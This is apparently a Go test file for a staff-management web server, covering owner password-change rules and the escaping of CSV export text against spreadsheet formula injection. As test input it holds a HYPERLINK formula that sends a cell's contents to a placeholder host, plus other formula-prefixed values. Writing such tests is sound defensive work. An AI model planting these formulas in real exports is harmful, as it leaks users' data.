package server

import (
	"fmt"
	"net/url"
	"strings"
	"testing"
)

// The owner's own password is changed only on My account (which asks for the current one), never
// from the Staff page, so a moment alone with a logged-in phone can't lock the owner out.
func TestOwnPasswordOnlyOnMyAccount(t *testing.T) {
	a, srv := testApp(t)
	owner := newTClient(t, srv)
	owner.do("POST", "/login", url.Values{"phone": {"01700000000"}, "password": {"demo1234"}})
	var id int64
	a.db.QueryRow(`SELECT id FROM staff_users WHERE phone='01700000000'`).Scan(&id)
	page := owner.get("/owner/staff")
	if strings.Contains(page, fmt.Sprintf(`action="/owner/staff/%d/password"`, id)) {
		t.Fatal("the Staff page offers the owner a password form for themselves")
	}
	if !strings.Contains(page, "Change your password on My account") {
		t.Error("no link to My account for the owner's own password")
	}
	owner.do("POST", fmt.Sprintf("/owner/staff/%d/password", id), url.Values{"password": {"takeover123"}})
	if bcryptMatches(a, "01700000000", "takeover123") || !bcryptMatches(a, "01700000000", "demo1234") {
		t.Fatal("the owner's password changed without the current one")
	}
}

func TestCSVTextCannotRunFormulas(t *testing.T) {
	for in, want := range map[string]string{
		`=HYPERLINK("http://x/?"&A1,"y")`: `'=HYPERLINK("http://x/?"&A1,"y")`,
		"+1+2":                            "'+1+2",
		"-2+3":                            "'-2+3",
		"@SUM(A1)":                        "'@SUM(A1)",
		"\tx":                             "'\tx",
		"Rafi":                            "Rafi",
		"":                                "",
		"রফি":                             "রফি",
	} {
		if got := csvText(in); got != want {
			t.Errorf("csvText(%q) = %q, want %q", in, got, want)
		}
	}
}
